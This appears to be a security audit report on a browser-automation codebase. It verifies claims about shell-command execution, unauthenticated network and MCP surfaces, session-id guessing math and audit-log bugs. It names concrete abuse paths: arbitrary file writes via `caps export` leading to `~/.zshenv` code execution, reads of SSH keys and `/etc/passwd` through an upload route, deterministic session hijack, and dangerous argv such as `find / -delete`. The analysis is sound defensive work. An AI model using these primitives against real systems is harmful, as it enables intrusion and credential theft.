# Research pass — 08-skillion-proc-hardening (v1)

**Stage:** S2 PROVE · **Method:** independent disproof attempts against every H1–H5 claim: full-crate greps for every gate setter, re-read of every cited site, re-derived math, executed the failing test, hunted counterexamples. Line numbers from the current working tree; where they drift from the proposal's citations the drift is stated.

---

## Verdict table

| Hypothesis | Verdict | Why (one line) |
|---|---|---|
| **H1** gate lattice + reachability proof | **PROVEN (with 2 corrections + 1 design gap)** | The critical check holds: whole-repo grep finds **zero** production setters of `gate_proc_allowed` (only `#[cfg(test)]` writes), so `spawn` is unreachable from the network today — latent-not-live CONFIRMED; but the broker row of the proof misattributes `"proc"` (it is not an installable capability), and the proposed P3 broker arm as written would be dead code. |
| H1.2 Steps 1–3 (T1/T3 attacker-reachable) | **PROVEN** | Self-signed proc install succeeds with no pin (verified in `install_skillion` + the in-repo test that asserts it); `origins: []` skips the origin check; every transport reaches `execute_command` unauthenticated. |
| H1.3 fixed-machine theorem (≥2 operator-side transitions) | **PROVEN, conservative** | The design actually forces 3 operator actions (O_pin + O_consent + O_gate); "≥2" holds — but P3 must be relocated to the runner arm to not be dead code, and the in-memory store + legacy-rows issues must be solved or the ceremony cannot function. |
| H1 pin enrollment / `set_operator_pubkey` | **PROVEN (claim) — with escalation of the finding** | Zero production callers verified; it is a `pub fn`, NOT a shell command, NOT an HTTP route, NOT an MCP tool; `INSERT OR REPLACE` allows silent trust-root rotation. The pin model is not "collapsible by an attacker calling it" — it is **unenrollable by anyone today** (not even the operator). |
| **H2** argv-array exec + C1–C9 enumeration | **PROVEN (enumeration incomplete, inconsequentially)** | Mechanism sound: `sh -c` site verified at skillion.rs:1162-1163 with no `current_dir`; C1–C9 miss arithmetic expansion `$(( ))` as a distinct parse class, but the fix removes the interpreter (all classes), so completeness is not load-bearing; in-repo argv-exec precedent already exists (video lane). |
| H2 residual risk honesty | **PROVEN** | The conceded residuals check out; full residual list derived in §Math (binary's own arg parser, argv[0] hole, NUL, setuid, cwd, env). |
| **H3** token model + WS Origin + MCP resolution | **PROVEN (with one material understatement)** | All cited code verified (no auth middleware, no Origin check, mcp `_` fallthrough, `browser_shell` advertised, `dispatch.rs` fail-closed pattern exists); **but the 6.7% hijack figure understates today: `GET /v1/sessions` returns every live session id unauthenticated, so hijack is deterministic (P=1), not probabilistic.** |
| H3 sess-nanos hijack math (~6.7%) | **PROVEN as arithmetic, UNCERTAIN as estimate** | Under the stated assumptions (Δ=60s, g=1µs, B=8, N=10⁶) the linear bound is 6.67% (exact 6.45%) — the math is right; but P scales linearly in g (0.6%…~100% across plausible granularities), B is unbounded in the Rust registry, and the id leak makes guessing unnecessary. |
| H3 registry lease/fencing absence | **PROVEN** | `SessionSlot` = {session, attachments counter, created_ms} — no token, no lease, no fencing (registry.rs:26-37). |
| **H4** Python parity claims | **PROVEN (with 2 example-level corrections)** | server.py:238 default-off, :255-258 conditional auth, :268-273 header-first tenant override (works even when fully tokened), upload exfil via `session.py:1271-1285`, download `dest_dir` via `download.py:200-204`, `--host` free-form (cli.py:21); corrections: Python `Path` does not expand `~` (exfil needs absolute paths), and the Rust lane has the same `dest_dir` primitive the proposal missed (`video`). |
| **H5** timeout verdict bug + ledger + 14-case matrix | **PROVEN** | Test re-executed this pass: FAILED at skillion.rs:1421 exactly as claimed; root cause verified (`?` at :1218 propagates the timeout `Err` before any `record_audit`); schema and verdict vocabulary verified; matrix has exactly 14 rows; **new**: `record_audit` itself swallows insert failures (`let _ =`). |
| New finding: `caps {export}` arbitrary write (live) | **PROVEN + escalated** | shell.rs:1726-1735 verified (absolute path, `create_dir_all`, `fs::write`, silent `let _`, reports `exported_bytes` regardless of write success); manifest contains page-controlled strings and JSON escaping does not neutralize `$(...)` inside double quotes ⇒ plausible `export → ~/.zshenv → next-shell exec` escalation (components verified; end-to-end not executed this pass). |
| New finding: `screenshot {dest_dir}` planting (live) | **PROVEN** | shell.rs:1762-1766: arbitrary dir, predictable `dosh-screenshot-{ms}.svg` name, page-derived SVG content. |
| New finding: predictable `sess-{nanos}` ids | **PROVEN** | Format is minted in `session.rs:237-242` (not registry.rs); hex of wall-clock nanos; see math for the probability question. |
| New finding: timeout test root cause | **PROVEN** | Reproduced + code-verified (see H5). |

**Severity holding:** the brief/proposal's CRITICAL-latent classification for the proc RCE chain stands (H1's core). The proposal's *separate* claim that the system is "already critically exposed without proc" is **stronger than stated**: in addition to `caps export` and `screenshot`, the unauthenticated surface includes a third arbitrary-directory write with fully attacker-controlled remote bytes (`video {dest_dir}`), and WS session hijack is deterministic via the id-leaking list endpoint.

---

## Per-hypothesis evidence

### H1 — the gate lattice and its reachability (the critical stress)

**The single most important check: does ANY production path set `gate_proc_allowed = true`?**

Whole-repo grep (`*.rs`, `*.py`, `*.js`, `*.ts`, `*.toml`, `*.json`; excluding `target/`, `research_repos/`) — every occurrence of `gate_proc_allowed`:

- `dosh-browser-core/src/session.rs:202` — field declaration `pub gate_proc_allowed: bool`
- `dosh-browser-core/src/session.rs:264` — `Session::new` default: `gate_proc_allowed: false`
- `dosh-browser-core/src/skillion.rs:1126` — the read: `if !session.gate_proc_allowed` → `denied_proc_gate`
- `dosh-browser-core/src/skillion.rs:1407` — write #1: `session.gate_proc_allowed = true;`
- `dosh-browser-core/src/skillion.rs:1428` — write #2: `session.gate_proc_allowed = true;`

`#[cfg(test)]` module starts at `skillion.rs:1281`; both writes (:1407, :1428) are inside it (verified by direct read of the module boundary and both test bodies: `test_proc_runner_wall_ms_timeout_kills_hanging_child` at :1404, `test_proc_runner_success_and_pin_policy` at :1426). **No production setter exists.** The proposal's claim (production writes: none; only :1407/:1428 cfg(test)) is verified. The H1 "latent-not-live" verdict is **CONFIRMED** — the severity is CRITICAL-latent, not CRITICAL-live.

**Every candidate mutation path, enumerated and closed:**

1. **The `gate` shell command** (shell.rs:2179-2213): top-level arg shortcuts for `eval`/`wasm`/`net|network` (:2182-2190), then `match gate_name` with arms `"eval"`, `"wasm"`, `"net"|"network"`, `"secret_reveal"|"secretReveal"`, and `_ => {}` (:2208) — **no `proc` arm**; unknown gate names are *silently ignored* (the command returns the current flags, success-shaped). No write to `gate_proc_allowed`. Reachable unauthenticated via A1/A2/A3 (dispatch.rs:147-154 forwards `browser_gate`; server.rs:125-127 and mcp.rs:414-429 reach `execute_command("gate")`), but it cannot flip the flag. Verified.
2. **Session construction**: `Session::new` sets `false` (session.rs:264); the registry creates sessions only via `Session::new` (registry.rs:56-62); `create_session` (server.rs:195-197) only calls `registry.create()`; the WS handshake is create-or-attach only (server.rs:200-206, 247-265). No flag injection.
3. **`Session` deserialization**: `pub struct Session` (session.rs:164) has **no serde derives** (checked every `#[derive]` in session.rs — :14/:30/:38/:46 belong to other types). `restore` (shell.rs:1160-1210) restores checkpoint *fields* (storage/html/url/cookies/history) into an existing session, never a Session object. No serde path into the flag.
4. **`fork`** (session.rs:1450-1455): builds `forked_session = Self::new(...)` (flag = false) and copies `gate_eval`, `gate_wasm`, `gate_network` — it does **not** copy `gate_proc_allowed` (nor `gate_secret_reveal`). Forking cannot propagate a proc grant.
5. **The capability broker** (skillion.rs:912-924): iterates `manifest.capabilities`; match is `"act" => allow_actions`, `"net.fetch" => session.gate_network`, `_ => true`. It computes `granted_caps` (data only — serialized into the child's stdin JSON at :1150-1156), and **never writes any session field**. The broker cannot arm the gate.
6. **Direct SQLite**: the flag is an in-memory Rust struct field, not a store column. Nothing reads it from storage.
7. **`fire_trigger` auto-run** (skillion.rs:1255-1274): runs skillions with `allow_actions=false` but through the same `run_skillion` gate chain — the proc arm still requires `gate_proc_allowed` (:1126). Triggers cannot spawn either. (Separately: `attach_skillion_store` — the only thing that arms trigger firing — has **no production caller**; see Discovery.)

**Does a manifest with `capabilities:["proc"]` auto-grant via the broker intersection?** No, for two independent reasons:
- `validate_manifest` (skillion.rs:152-166) rejects unknown capabilities at install: `valid_caps = [dom.read, act, net.query, net.fetch, storage, cookies, image.decode, emit, log, snapshot, kv, on_delta]` — **`"proc"` is not in the list**, so a manifest declaring it is refused with `unknown skillion capability 'proc'` before any store write.
- Even if it were installable, the broker's grant decision is not the proc gate: the proc arm is keyed on `runner.kind == "proc"` (:1125-1126), not on any capability string; and a proc skillion with `capabilities: []` passes the broker loop trivially.

**Correction to the proposal (T3 row / P3):** the claim "capability broker passes `"proc"` via `_ => true` (:913-919)" is factually wrong — `"proc"` can never reach the broker because install-time validation rejects it, and the broker is not on the proc authorization path at all. This correction matters for the **fix design**: the proposal's P3 (`"proc" => gate_proc_allowed ∧ pinned ∧ consented` in the broker) would be **dead code** for the proc class — the broker only ever sees the 12 valid capability strings, none of which is `"proc"`. The pinned∧consented∧gate predicate must be placed in the **proc runner arm** (at the site of :1126-1147) and in `install_skillion`, not (only) in the broker. P3's other half (replace `_ => true` with a closed-world match) is still correct and independently valuable: today 10 of the 12 valid capability strings bypass session gates entirely.

**The install path (stress #2):** `install_skillion` (skillion.rs:437-508):
- `validate_manifest(&manifest)?` first (skillion.rs:440).
- proc requires a signature present: `if manifest.runner.kind == "proc" && manifest.signature.is_none()` → Err (:441-443).
- `get_operator_pubkey(store)` → None by default (:455; the `skillion_config` table is created lazily by `set_operator_pubkey`, skillion.rs:260).
- `verify_ed25519_signature_with_pin` (skillion.rs:212-241): crypto check first (:215-221 — `verify_ed25519_signature` at :174-190 verifies against the **manifest-embedded** key, self-signable); `match (pinned_pubkey_hex, sig_opt)`: `(Some,Some)` → `pinned_verified` or `pin_mismatch` (valid:false for mismatch, :228-235); **`_` arm → `valid: true, authenticity: "integrity_only_self_signed"`** (:236-241) — verified exactly as the brief claims (brief cited :242-247; actual :236-241 in this tree).
- Install proceeds on `sig_check.valid` only (:455-459). **With no pin, any self-signed proc skillion installs.** No `record_audit` call anywhere in `install_skillion`; no consent table exists.
- The in-repo test `test_proc_runner_success_and_pin_policy` (skillion.rs:1426-1437) **asserts this behavior**: self-signed install succeeds with `authenticity == "integrity_only_self_signed"` — the test the proposal says must flip (H5 matrix row 2) does assert the opposite of the fix.

**What the broker does with the signature verdict at run time:** the run-time re-verify (skillion.rs:1131-1147) re-checks with the *current* pin; `!sig_check.valid` → `denied_signature`. So a pin enrolled *after* a self-signed install locks that row out at run time (`pin_mismatch` → valid:false). Verified. But note the asymmetry the proposal correctly flags: the strictness exists only in the pin-unset→set direction; a legacy attacker row in a never-pinned store stays one flag-flip away (see Counterexamples).

**`set_operator_pubkey` (stress #3 — the pin-model-collapse question):**
- Definition skillion.rs:253-268: hex-decodes, requires 32 bytes, `CREATE TABLE IF NOT EXISTS skillion_config`, then `INSERT OR REPLACE INTO skillion_config (key, value) VALUES ('operator_pubkey', ?1)` with lowercasing.
- Callers: grep over the whole crate finds exactly one call — skillion.rs:1447, inside the `#[cfg(test)]` module (in `test_proc_runner_success_and_pin_policy`). **Zero production callers.** It is not a shell command (no arm in shell.rs's ~90-command match), not an HTTP route (server.rs router :82-92), not an MCP tool (mcp.rs tools + fallthrough only reach `execute_command`).
- **Answer to "if an attacker can call it BEFORE install, does the pin model collapse?"**: an attacker *cannot* call it today — there is no call path from any attacker-reachable surface, and the store is in-memory so the `caps export` file-write primitive cannot forge the SQLite `skillion_config` row either (JSON bytes into a `.db`/memory table is not a write path). The pin model doesn't collapse — it is **absent**: no ceremony exists, so nobody, including the operator, can enroll a pin without writing Rust code. Two properties to fix: (a) the ceremony (proposal §H1.5) must keep enrollment **out of `execute_command`** — if it were added as a shell command it *would* be reachable via all three unauthenticated transports, and then the collapse is real: attacker calls `set_operator_pubkey(attacker_pk)` then installs self-signed proc manifests that verify as `pinned_verified`; (b) `INSERT OR REPLACE` means a second call **silently rotates the trust root** — the ceremony's no-overwrite refusal is not optional hardening, it is required (current function allows silent rotation by any future caller).
- **New constraint the proposal missed (feasibility-critical):** `ShellStore::new(None)` opens an **in-memory** SQLite connection (shell.rs:137-142). The REST server (bin/dosh.rs:407) and MCP mode (:418) both use `ShellStore::new(None)`; only `dosh shell --database <path>` (bin/dosh.rs:287-289) persists. Consequences: (i) a CLI ceremony writing a pin to a disk store **cannot reach the server's store** — serve mode has no `--database` flag, so under the proposal as written, P1 (`require pinned_verified for proc install`) would make proc installs *permanently impossible* on the network lane (fail-closed into a dead capability class — safe, but it should be a decision, not an accident); (ii) the audit ledger is also in-memory on the server lane — "the ledger can answer for every row ever written" only holds within the process lifetime. The fix must add a persistent-store option to serve mode (or another operator-side channel into the server's store) for pin/consent to be meaningful there.

**The "one spawn site" claim (stress):** literally false, materially true. `Command::new` appears at: session.rs:1799/:1804 (`yt-dlp --version`, `python3 -m yt_dlp --version` probes), session.rs:1889 (yt-dlp with a fixed argv array and a `--` separator before the URL — session.rs:1889-1920), video.rs:103/:114/:200 (yt-dlp/ffmpeg, argv arrays), device.rs:43-59 (`sysctl -n` probes, fixed args), bin/dosh.rs:120 (CLI-side python launch). **Only skillion.rs:1162-1163 spawns a shell interpreter over an attacker-authored string.** The others are fixed-binary argv-array execs — which is *supporting evidence for H2*: the argv-array pattern the proposal designs already exists in-repo (video lane), with the `--` end-of-options idiom (session.rs:1917).

**Theorem check (≥2 operator-side transitions):** under the fixed machine, `spawn`'s predecessors are T5 ← `gated_proc_allowed` ← T4 (O_gate, console-only) ← `gated_origin_ok` ← T2' (O_pin + O_consent + key). Since store rows only come from `install_skillion` (no other writer of the `skillions` table in production code), any path to spawn traverses T2' and T4: that is **three** operator-side actions in two kinds (install-side and session-side). "≥2" holds, conservatively. The EUF-CMA assumption arithmetic (q_sig ≤ 2^60 × Adv ≤ 2^-128 → ≤ 2^-68) checks out; the 128-bit security framing for Ed25519 is standard.

### H2 — argv-array exec and the C1–C9 enumeration

**The spawn site, verified:** skillion.rs:1161-1170 — `tokio::process::Command::new("sh").arg("-c").arg(&artifact_cmd)` (:1162-1163), `.env_clear()` (:1165), `PATH=/usr/bin:/bin:/usr/sbin:/sbin` (:1166), stdin/stdout/stderr piped, `.kill_on_drop(true)` (:1170), stdout read cap 1 MiB / stderr 64 KiB (:1197-1199 region). **No `.current_dir()`** — the child inherits the server's cwd (the proposal's information-leak/relative-write note is correct). The child also receives a JSON line on stdin built from attacker-controlled `input_args` (:1150-1156) — under `sh -c` the artifact script may `read` it; under argv-exec it becomes inert data.

**The class enumeration:** C1 (chaining `;` newline `&` `||` `&&`), C2 (pipes), C3 (redirection), C4 (command substitution `$( )` `` ` ` ``), C5 (globbing), C6 (quoting/escape forgery), C7 (word-splitting/IFS), C8 (variable/tilde expansion), C9 (process/brace substitution) — all are real interpretation classes of `sh -c`. **Counterexample to completeness:** arithmetic expansion `$(( ))` is a distinct parse class missing from C1–C9 (POSIX; dash and bash both support it; it can nest command substitution, e.g. `$(( $(cmd) + 1 ))`). Also `!` (pipeline negation) and `;;`/`;&` (case terminators) are control operators adjacent to C1. This does not weaken the fix — the point of argv-exec is that *no* parser runs, so the enumeration's completeness is rhetorical, not load-bearing — but the research record should not call C1–C9 exhaustive. R3's rejection (blocklists are provably incomplete) remains correct.

**Residual risk under argv-exec, derived honestly (what the change does NOT fix):**
1. The allowlisted binary's own argument parser is a full language of its own: `curl --output /abs/x url` (arbitrary write with fetched bytes), `find / -delete`, `jq --rawfile /etc/passwd`, and any interpreter (`python3 -c …`) if ever allowlisted. `B_allowlist = ∅` default + operator extension is therefore the load-bearing part of H2, and the per-skillion template must fix argument *shape* (the proposal concedes this).
2. argv[0] must come from the operator allowlist as an absolute path — never from a template hole; holes in flag positions must be impossible (template is positional and closed).
3. NUL: execve cannot carry NUL in argv — reject, don't truncate (proposal covers).
4. cwd must be set to a fresh temp dir (today it inherits the server cwd — verified absent).
5. `env_clear()` leaves the child with *only* PATH: no HOME/TMPDIR. Some binaries behave differently (or fail) — the design should set a minimal explicit env and say so.
6. Setuid/setgid binaries must be excluded from the allowlist (a per-deployment audit; a static deny of known-setuid paths is cheap).
7. argv size limits (per-arg ~128 KiB–2 MiB depending on OS) bound input length — a bound, not a vuln.

### H3 — token model, WS Origin, MCP tool-name resolution, session-id math

**Transports (all verified):**
- Router: server.rs:82-92 — no auth middleware on any route (`/health`, `/v1/tools`, `/v1/invoke`, `/v1/read`, `/v1/search`, `/v1/ask`, `/v1/sessions` GET+POST, `/v1/attach`).
- `invoke_command` (server.rs:106-127): `browser_*` → `dispatch::invoke`; **else raw `execute_command(&req.command, …)`** — the full shell, unauthenticated.
- `attach_ws` (server.rs:224-227): `ws.on_upgrade(...)` with **no Origin check, no token check**. Handshake parse failure fails *open* (server.rs:247-250: `unwrap_or(AttachHandshake{session_id:None,…})` — malformed first frame creates a new session rather than closing).
- `run_bridge_command` (server.rs:316-343): non-`browser_*` → raw `execute_command`. (Proposal cited :343 ✓.)
- MCP: `browser_shell` advertised (mcp.rs:94-99) and dispatched (mcp.rs:368-374); `_` fallthrough (mcp.rs:414-429): `browser_*` → dispatch, **else `execute_command(name, arguments)` — the tool name is the command string**. `tools/call {"name":"skillion.install"}` executes the installer today (mcp.rs:424-429 → shell.rs:2549); `{"name":"caps","arguments":{"export":"/abs/path"}}` executes the arbitrary write. Enumerating what an unauthenticated MCP client (stdio, from a compromised agent context) reaches: **the entire `execute_command` surface** — ~90 command arms (shell.rs:544-2598), including `eval` (arbitrary JS in the page realm, eval gate default-true), `skillion.install`/`skillion.run` (persistent installs, `allow_actions` caller-set at shell.rs:2565), `login`/`submit_otp`/`auth.import` (credential surface), `net.*` (fetch from the host's network position), `cookies`/`storage`/`read` (page + secret exfil), `caps export` / `screenshot dest_dir` / `video dest_dir` (file writes — see Discovery), `wasm`, `checkpoint`/`restore` (session state), plus all `browser_*` dispatch tools (~40).
- The already-correct pattern the fix mirrors: dispatch.rs:163-165 `_ => Err(format!("unknown tool: {}", name))` + `test_invoke_unknown_tool` (dispatch.rs:173-180) — verified. `browser_gate` forwards to the gate command (dispatch.rs:147-154); `browser_shell` in dispatch builds a **fresh `ShellStore::new(None)`** (dispatch.rs:155-158) — the store-identity divergence the proposal flags is real (installs via dispatch's `browser_shell` land in a throwaway store; via server.rs's raw path they land in the server's store).
- Epoch-fencing idiom: the real code is the `act` gateway (shell.rs:630-648, `expected_epoch` vs `session.document_epoch`); shell.rs:3509 is the *test* for it — the proposal's citation points at the test, not the implementation (drift, not an error).

**Registry / lease / fencing:** `SessionSlot` (registry.rs:26-37) = {`session: Arc<Mutex<Session>>`, `attachments: AtomicU64`, `created_ms: u64`} — **no token, no lease, no fencing**. Attach by id requires only the id string (registry.rs:87-105); `exclusive` only refuses when `attachments > 0`; attach to an unknown id creates a fresh session and returns its real id (registry.rs:92-96, server.rs:259-265). The proposal's "token design must not assume lease/fencing" premise is verified.

**Session id format:** minted in `Session::new` (session.rs:237-242) — `"sess-{:x}"` of `SystemTime::now()` nanos as u64 — not in registry.rs (the task's "verify the id format in registry.rs" locates the *use*, not the *mint*). Predictable-by-construction. The math is re-derived below.

### H4 — Python parity (all core claims verified)

- **Auth off by default:** `api_token = os.environ.get("WR_API_TOKEN", "")` (server.py:238); `tenant_tokens` parsed from `WR_TENANT_TOKENS` (server.py:239-250); the middleware authenticates **only** `if (api_token or tenant_tokens) and request.url.path.startswith("/v1")` (server.py:255-266) — with no tokens configured there is no auth at all, on any bind.
- **Tenant bypass:** server.py:268-273 — `header_tenant = request.headers.get("x-tenant-id", …)`; `if header_tenant: tenant_id = header_tenant` **takes precedence over the token-derived tenant** (:271-272). So even a fully-authenticated tenant-scoped token holder can act as any tenant by setting the header. Verified exactly as claimed.
- **Upload exfil:** route server.py:653-659 (`/v1/sessions/{sid}/upload`, `body.file_path`) → `session.upload` → session.py:1271-1285: `p = Path(item); if p.is_file(): … base64.b64encode(p.read_bytes())` into the returned page model — arbitrary local-file read (any readable file: `~/.ssh/*`, `~/.aws/*`, `/etc/passwd`). *Correction to the proposal's example:* Python `Path` does **not** expand `~` — the payload must use absolute paths (`/Users/x/.ssh/id_ed25519`); the primitive is unchanged.
- **Download dest_dir:** route server.py:704-708 → session.py:798-807 → download.py:200-204: `tempfile.NamedTemporaryFile(prefix="wr-download-", delete=False, dir=dest_dir or tempfile.gettempdir())` — arbitrary write directory with **fully attacker-controlled content** (bytes fetched from the caller's URL). Worse than the Rust `caps export` (whose content is JSON); equal to the Rust `video dest_dir` (Discovery).
- **Host:** cli.py:21 `--host` default `127.0.0.1`, arbitrary values accepted (`0.0.0.0`); `--max-live 8` (cli.py:26). Verified.
- **No auth tests exist:** grep of `webresearch/tests/` for `WR_API_TOKEN|x-tenant-id|WR_TENANT_TOKENS` → only `server.py` itself matches. The proposal's "no auth tests to break" is verified.

### H5 — the honest-verdict ledger and the failing test

**Reproduced this pass** (the proposal's claim was from its own turn; re-executed independently):

```
$ cargo test --lib skillion::tests::test_proc_runner_wall_ms_timeout_kills_hanging_child -- --exact
test skillion::tests::test_proc_runner_wall_ms_timeout_kills_hanging_child ... FAILED
thread ... panicked at dosh-browser-core/src/skillion.rs:1421:9:
assertion failed: audit.iter().any(|a| a["skillion"] == "hang.test" && a["verdict"] == "error")
```

**Root cause verified in code:** the wall-budget branch returns `Err("proc exceeded wall_ms budget …")` from the async block (skillion.rs:1197-1213); `let (status, stdout_raw, stderr_raw) = crate::step::drive_async(proc_fut)?;` — the `?` is at **:1218** in this tree (proposal said :1216; two-line drift, same structure) — propagates the timeout `Err` **before** any `record_audit`. The non-zero-exit path audits `verdict:"error"` at :1223, the success path audits `"ok"` at :1227; the timeout path writes **no row**. The kill itself works (`kill().await` + partial-output collection, :1199-1206); the disclosure is what's missing. The proposed fix (one `record_audit` with `verdict:"timeout_killed"` before the `?`) is correct and minimal.

**Ledger schema verified:** `skillion_audit` (shell.rs:173-180): id, timestamp, skillion_name, runner_kind, origin, caps_used, fuel_used, bytes_out, verdict, error — the 10 columns the proposal lists. Existing verdict vocabulary (grep): `denied_origin` (:886), `denied_warrant_expired` (:894), `denied_integrity` (:903), `denied_capability` (:917), `denied_gate` (js :927, wasm :987), `denied_proc_gate` (:1128), `denied_signature` (:1144), `error` (js :979, wasm :1119, proc :1223), `ok` (js :965, wasm :1101, proc :1227). The proposal's failure-mode enumeration matches; the five new verdicts are additive and schema-compatible (verdict is TEXT).

**Secondary honesty bug inside the ledger itself (new):** `record_audit` does `let _ = conn.execute(INSERT …)` (skillion.rs:704-721) — an audit-insert failure is swallowed silently. The mechanism that exists to prevent silent skips can itself silently skip. The fix should at minimum log insert failures loudly (stderr) or count them; otherwise "no row" cannot be distinguished from "row lost".

**Acceptance matrix:** 14 rows counted in the proposal (10 Rust + 4 Python) — matches the brief's "14-case" framing. Two rows' preconditions verified concretely: `proc_self_signed_install_refused` — today's opposite is asserted by `test_proc_runner_success_and_pin_policy` (skillion.rs:1426-1437), so the flip is real test churn; `mcp_unknown_tool_refused` — today `tools/call {"name":"skillion.install"}` executes (mcp.rs:424-429).

**Correction (minor):** the proposal says "every existing proc test (skillion.rs:1404-1465, 6+ tests) constructs sessions with gate_proc_allowed = true" — there are exactly **2** proc tests that set the flag (:1407, :1428); the 1404-1465 range also contains the pin-policy assertions inside the second test. The rewrite scope is smaller than stated.

---

## Math/logic re-derivations

### M1 — session-id hijack probability ("is 6.7% right?")

**Setup (verified).** `id = "sess-" + hex(N)`, `N =` nanoseconds since Unix epoch as u64 (session.rs:237-242). Attach requires only the id (registry.rs:87-105). A wrong guess does not error — it creates a fresh session and returns its real id (server.rs:259-265), so misses are detectable (resolved id ≠ guessed id) and each attempt also plants a session in the unbounded registry HashMap (a free DoS side effect).

**Model.** Victim session created at an unknown time inside a window of width `W` seconds; wall-clock granularity `g` (consecutive `SystemTime::now()` readings differ by ≥ g); `B` live sessions with distinct creation times; `N_a` attach attempts, each one guessed id. Candidate id space ≈ `W/g`. Per-guess hit probability against one specific session = `g/W`; against any of B (union bound, exact while `B·g ≪ W`) = `B·g/W`. Then:

```
P(hit ≥ 1) = 1 − (1 − B·g/W)^N_a  ≈ 1 − e^(−N_a·B·g/W)  ≈ N_a·B·g/W   (when N_a·B·g ≪ W)
```

**Proposal's numbers:** Δ=60 s half-window (W = 2Δ = 120 s), g = 1 µs, B = 8, N_a = 10⁶.
Linear: `N_a·B·g/W = 10⁶ · 8 · 10⁻⁶ / 120 = 8/120 = 0.0667` → **6.67%**.
Exact: `1 − e^(−0.0667) = 0.0645` → **6.45%**.
The proposal's "≈ 6.7%" is the linearization of a correct model under its stated assumptions. The arithmetic is right.

**Stress on the assumptions (why I downgrade the *estimate* to UNCERTAIN):**
1. **Granularity g is assumed, not measured.** P is linear in g until saturation: g = 100 ns → 0.65%; g = 1 µs → 6.5%; g = 10 µs → 1 − e^(−0.667) = 48.7%; g = 100 µs → 1 − e^(−6.67) ≈ 99.9%. macOS `SystemTime` effective granularity is typically tens-to-hundreds of ns on Apple Silicon and can be ~1 ms on coarse VM clocks. The honest claim is "between sub-1% and ~100% depending on host clock granularity; 6.7% is one mid-range point," not a measured fact.
2. **B = 8 is the Python daemon's cap** (`--max-live 8`, cli.py:26). The Rust `SessionRegistry` is unbounded — P scales linearly in B.
3. **Δ = 60 s is generous to the attacker's ignorance.** `POST /v1/sessions` creates a session and returns its id — i.e., a fresh nanos reading — collapsing the attacker's uncertainty about *adjacent* creations to round-trip scale.
4. **The guessing model is moot today (deterministic leak).** `GET /v1/sessions` (server.rs:191-196) returns **every live session id** (`registry.list()` → `"session_id": id`, registry.rs:74-86), unauthenticated. Any process that can reach `127.0.0.1:4747` reads the ids directly and attaches: **P = 1, not 6.7%.** The 6.7% figure understates today's exposure; it becomes relevant only *after* an id-hiding fix, which is exactly why the CSPRNG session token must replace the id as the attach capability.

**Birthday/collision math (same-nanos id collisions).** Two `Session::new` calls inside the same g-window produce identical ids; `registry.create` then does `HashMap::insert(same_key, …)` which **replaces** the first slot — the first session is silently orphaned (its Arc lives on with its creator but is unreachable by id). Per-pair collision probability ≈ `g/T_create` where `T_create` is the inter-creation interval. `Session::new` performs real work (SessionPool::new(8), ledger clone, etc.), so sequential creates are ≥ milliseconds apart: on g = 1 µs clocks, P_pair ≈ 10⁻⁶/10⁻³ = 0.1% per concurrent pair — negligible; on coarse clocks (g ≥ 1 ms, some VMs) collisions under concurrent creation become plausible. Security impact low (orphan/DoS, not hijack); robustness impact real — `test_sessions_are_isolated` (registry.rs:141-148) asserts `id1 != id2` and would flake there. A 128-bit CSPRNG token with regenerate-on-collision removes the class.

### M2 — token entropy

- **128-bit CSPRNG session token:** per-guess hit ≈ `B·2⁻¹²⁸`. N_a = 10⁶, B = 8: `8·10⁶ / 3.403·10³⁸ = 2.35·10⁻³²` ✓ (proposal: 2.4·10⁻³² — matches to rounding).
- **256-bit server token:** `N_a·2⁻²⁵⁶ ≈ 10⁶/1.16·10⁷⁷ ≈ 8.7·10⁻⁷²` — negligible.
- **Birthday on 128-bit tokens:** ~50% collision requires ~2⁶⁴ minted tokens (`n²/2·2⁻¹²⁸`); at 10³ tokens/s for a year (~3.15·10¹⁰) collision probability ≈ 1.5·10⁻¹⁸. Non-issue; registry key existence makes collisions detectable — regenerate.
- **Gap vs. today:** replacing a `W/g`-sized chronological id space (~10⁸ candidates under the proposal's assumptions, unbounded in B) with 2¹²⁸ is the entire design mandate; the numbers confirm the proposal's conclusion ("registry identity must be random, not chronological").

### M3 — H1's authorization predicate (logic re-check)

`Authorization ≠ Integrity`: `SignatureCheck` separates `valid` (crypto+pin-policy) from `authenticity` (identity) and *discloses* "authenticity NOT verified" (skillion.rs:236-241) — but `install_skillion`'s proc guard consumes only `.valid` (:455-459) and the run-time check likewise (:1142-1147). The proposal's Direction-3 reading (honest labeling used dishonestly as a gate) is verified. The fix predicate `authenticity == "pinned_verified" ∧ consent-row-exists` is strictly stronger than `.valid` and behaves correctly on the pin-unset default (`integrity_only_self_signed` ≠ `pinned_verified` → deny), which is exactly the fail-closed property P1 needs. One refinement the proof should adopt: the pinned∧consented check belongs in the **runner arm** (and install), not the broker (see H1 correction above) — as written, P3's `"proc"` arm can never fire.

### M4 — H2's language-reduction claim

Today: `L_sh = { all programs × all arguments }` via a Turing-complete interpreter — C1–C9 (+ arithmetic expansion) compose arbitrarily. After: `L_argv = B_allowlist × template-shaped args`, each arg an opaque string to the kernel. The reduction from an infinite enumerable-language surface to a finite operator-declared one is correct. The residual (allowlisted binaries' own arg languages) is conceded in the proposal and enumerated in §H2 evidence above. The claim "the argv path eliminates C1–C9 by construction" is TRUE for every class *including* the missing `$(( ))` class — completeness of the enumeration is not load-bearing for the fix's correctness.

---

## Counterexamples & edge cases

1. **Re-arm counterexample (the reason "default false" is not a fix):** adding `"proc" => { session.gate_proc_allowed = allowed }` to the `gate` match (shell.rs:2196-2208, next to its four siblings) converts latent→live in one commit reachable by two unauthenticated HTTP calls. Verified the plumbing exists today (`gate` reachable via server.rs:125-127, mcp.rs:424-429, dispatch.rs:147-154). This is H1's strongest argument and it survives verification.
2. **Silent gate no-op:** the `gate` command `_ => {}` arm (shell.rs:2208) *silently ignores* unknown gate names and returns success JSON — an unauthenticated caller (or an operator) cannot distinguish "proc is a gate" from "proc was set". Under the honesty rules this is itself a bug the fix should include: unknown gate names must produce an explicit error.
3. **Legacy-row edge case (fix gap):** a proc row installed *pre-fix* (integrity-only) stays runnable-by-flag if the operator never enrolls a pin post-fix — the run-time re-verify's `_` arm still yields `valid:true`. Run-time is only pin-strict *after* a pin exists (skillion.rs:1131-1147). The fix needs a startup sweep (refuse/deny legacy proc rows lacking a consent row) or a run-time consent check; P1 alone does not retroactively protect.
4. **In-memory-store edge case (fix gap):** pin/consent ceremony via CLI cannot reach the server's store today (serve mode = `ShellStore::new(None)`, no `--database` flag; bin/dosh.rs:399-413, shell.rs:137-142). Without a persistent-store option on serve mode, P1 makes proc permanently unusable on the network lane — acceptable only as an explicit decision.
